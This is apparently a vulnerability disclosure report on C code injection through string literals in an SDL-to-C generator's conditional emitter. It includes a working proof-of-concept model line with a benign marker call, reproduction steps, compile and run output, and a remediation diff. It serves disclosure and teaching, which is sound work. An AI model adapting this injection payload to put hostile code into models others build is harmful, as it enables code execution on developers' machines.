# C Source Injection Through String Literals in a Generated Conditional Expression

| Field | Details |
|---|---|
| **Report ID** | RPT-SRC-025 |
| **Category** | Source Code Review |
| **Severity** | High |
| **CVSS v3.1** | 8.6 (`CVSS:3.1/AV:L/AC:L/PR:N/UI:R/S:C/C:H/I:H/A:H`) |
| **CWE** | CWE-94: Improper Control of Generation of Code ('Code Injection') |
| **OWASP** | Not applicable. |
| **Affected Component** | Conditional-expression emitter in the C code generator of an SDL modeling toolchain |
| **Status** | Reported |

---

## 1. Executive Summary

An SDL-to-C code generator renders `if … then … else … fi` expressions whose branches are text strings by replacing every apostrophe with a double quote instead of escaping the value. A model author can therefore place a crafted string in a branch so that the generated C string literal ends early and the remainder becomes executable C. When the developer compiles and runs the generated program, code chosen by the model author executes with the developer's privileges.

## 2. Vulnerability Description

SDL text literals are delimited by apostrophes; C string literals are delimited by double quotes. The generator converts one to the other with a naive character replacement:

```python
then_value = cond.value['then'].value.replace("'", '"')
```

The rewritten text is then interpolated unquoted into a generated ternary expression:

```c
ctxt.textvar[i] = ((true) ? "ab" , injected_call() , "cd" : "no")[i];
```

Because the replacement does not escape embedded double quotes, apostrophes, or backslashes, a value that already contains a `"` closes the generated C string early. Everything between that quote and the next one is ordinary C tokens — in the demonstrated case a comma expression calling a function — and the trailing fragment re-opens a string so the expression still parses. The generator reports zero warnings and zero errors, and the compiler accepts the result (emitting at most an unused-value warning).

## 3. Affected Component

- Application / module: the C code generator, conditional-expression emitter (`emit_conditional`)
- Endpoint or file: `codegen.py` — ternarisation of `if … then … else … fi` values
- Version: `Not disclosed`

## 4. Root Cause Analysis

```python
def emit_conditional(self, cond):
    # Both branches are rewritten with a plain character replacement.
    then_literal = cond.value['then'].value.replace("'", '"')
    else_literal = cond.value['else'].value.replace("'", '"')

    # The rewritten text is pasted straight into generated C.
    out = "((%s) ? %s : %s)" % (cond_expr, then_literal, else_literal)
    return out
```

Risky line by line:

- `.replace("'", '"')` — quote-style conversion is not escaping. A `"` already present in the SDL value survives unchanged and terminates the generated C literal.
- The converted value is concatenated into the output without passing through the string-literal helper that the codebase already provides (`c_string_literal()`, which SDL-unescapes and then C-escapes). That helper is used elsewhere but not on this path.
- No validation rejects C syntax characters (`,`, `(`, `)`, `;`) inside a branch value, so injected tokens become real C operators and calls.
- The trailing `, "cd"` fragment in the payload keeps the ternary syntactically valid, so no error is raised at any stage.

## 5. Prerequisites and Attack Scenario

- The attacker can supply or modify an SDL model that the victim builds.
- The victim runs the normal workflow: generate C, compile, and run the resulting program.
- No account, credentials or network access on the victim's machine is required by the attacker.

Attack narrative: a model is shared as an ordinary source artifact — an example project, a patch, a downloaded repository. One task line contains a conditional whose "then" branch is a crafted string. The generator accepts it as valid SDL, the compiler accepts the generated C with only a warning, and the injected call runs every time the generated program reaches that statement.

## 6. Steps to Reproduce

1. Start an isolated, network-disabled container from the prebuilt image that pins the generator, the ASN.1 support-code generator and the C compiler; confirm the pinned generator release.
2. Copy a genuine sample model, its ASN.1 data-view file, and the small starter program that the project uses to invoke the generated code into a fresh working directory.
3. **Attacker step.** Locate one ordinary assignment task line (for example `task textvar := 'world';`) and replace only that line with a conditional whose "then" branch ends the C literal and injects a harmless call:

   `task textvar := if true then 'ab" , fputs("POC_MARKER",stderr) , "cd' else 'no' fi;`

4. **Victim step.** Run the generator in C-output mode on the modified model. It reports zero warnings and zero errors and writes the generated `.c`, `.h` and datamodel files.
5. Inspect the generated C around the marker: the injected call appears inside a live ternary expression, not inside a `//` comment.
6. Generate the ASN.1 support sources and compile the generated C; the compiler emits one `-Wunused-value` warning and exits successfully.
7. Optionally confirm the compiled fingerprint: `nm -u` on the object file lists the C library symbol behind the injected output call alongside `stderr`.
8. Link the generated code with the project's starter program, run it, and observe the marker on standard error; it is printed once for each character copied into the target string.
9. Confirm a clean exit status (`0`) for the run.

## 7. Proof of Concept

The single modified model line (only change to the model):

```text
task textvar := if true then 'ab" , fputs("POC_MARKER",stderr) , "cd' else 'no' fi;
```

The generator accepts it:

```sh
GEN=...          # pinned generator CLI
$GEN --toC model.pr
# [INFO] Parsing complete. Summary, found 0 warnings and 0 errors
# [INFO] Generating C code
```

The generated C contains the payload as real code:

```c
   // textvar := if true then 'ab" , fputs("POC_MARKER",stderr) , "cd' else 'no' fi (line,col)
   {
      AsnUint var_counter_10;
      for(var_counter_10 = 0; var_counter_10 < N; var_counter_10++)
      {
         ctxt.textvar[var_counter_10] = ((true) ? "ab" , fputs("POC_MARKER",stderr) , "cd" : "no")[var_counter_10];
      }
   }
```

Compile, link and run:

```sh
$ASN1GEN -c dataview-uniq.asn model_datamodel.asn
cc -Wall -c model.c -o model.o        # exits 0, one -Wunused-value warning
nm -u model.o | head -20              # shows the C library output call and stderr
cc -Wall model.c harness.c dataview-uniq.c -o demo
./demo 2>&1 | grep -o "POC_MARKER" | head -5
# POC_MARKER
# POC_MARKER
# POC_MARKER
# POC_MARKER
# POC_MARKER
```

## 8. Evidence

| ID | What was done | What was observed |
|---|---|---|
| E-01 | Replaced one assignment line in a sample model with a crafted conditional | Only that line changed; the rest of the model was untouched |
| E-02 | Ran the generator on the modified model | Zero warnings and zero errors; generated C written |
| E-03 | Inspected the generated ternary expression | Injected call appeared as live C tokens between two string literals, not inside a comment |
| E-04 | Compiled the generated C to an object file | Compiler exited 0 with a single unused-value warning |
| E-05 | Inspected undefined symbols in the object file | The C library output call and `stderr` reference from the payload were present |
| E-06 | Linked and ran the generated program | The marker string was printed many times (once per character of the target string) and the program exited 0 |

## 9. Impact

- **Confidentiality:** High — injected C runs with the victim's privileges and can read and transmit accessible data.
- **Integrity:** High — attacker-chosen statements are compiled into the generated program and executed during normal use.
- **Availability:** High — injected statements can terminate or disrupt the generated program.
- **Business impact:** A single model line, accepted without warning, produces a binary containing attacker code. In CI this means unreviewed code can reach build artifacts that are distributed downstream.

## 10. Severity Justification

- `AV:L` — the malicious model must be built locally; there is no remote attack surface.
- `AC:L` — no special conditions beyond the victim building the model.
- `PR:N` — no privileges are needed to hand a model to a victim.
- `UI:R` — the victim must open, build and run the model.
- `S:C` — the injected code executes in the generated binary, a component distinct from the generator.
- `C:H/I:H/A:H` — arbitrary C executes with the victim's privileges; the linked executable printed the injected marker, confirming runtime execution rather than mere text presence.

## 11. Remediation

1. Use the existing safe literal helper (`c_string_literal()` — SDL-unescape, then C-escape) for both branches of every generated conditional, instead of character replacement.
2. Add regression tests with embedded apostrophes, double quotes, backslashes, newlines and Unicode separators in conditional branch values.
3. Treat any generated-source emitter as security-sensitive: assert that each interpolated value is a syntactically complete, escaped literal.

```diff
- then_literal = cond.value['then'].value.replace("'", '"')
- else_literal = cond.value['else'].value.replace("'", '"')
+ then_literal = c_string_literal(cond.value['then'].value)
+ else_literal = c_string_literal(cond.value['else'].value)
```

## 12. Key Takeaways for Learners

- Quote-style replacement is not escaping; a single unescaped `"` is enough to break out of a generated literal.
- Payloads that remain syntactically valid (here, a comma expression closed by a second string) let an injection pass both the parser and the compiler with no error.
- Verify execution, not just text presence: the compiled symbol and the printed marker distinguish "the string appears in the output" from "the code runs".
- Searching a generator for `replace("'", '"')`, `%s` interpolation and manual quoting quickly surfaces this entire bug class.
- The presence of a correct helper in the codebase does not protect the paths that do not call it; review is per-sink, not per-project.

## 13. Timeline

| Phase | When |
|---|---|
| Discovered | Day 0 |
| Reported | `Not provided in the original report.` |
| Fixed | `Not provided in the original report.` |

## 14. References

- CWE-94: Improper Control of Generation of Code ('Code Injection') — https://cwe.mitre.org/data/definitions/94.html
- CWE-116: Improper Encoding or Escaping of Output — https://cwe.mitre.org/data/definitions/116.html
- OWASP: Code Injection — https://owasp.org/www-community/attacks/Code_Injection
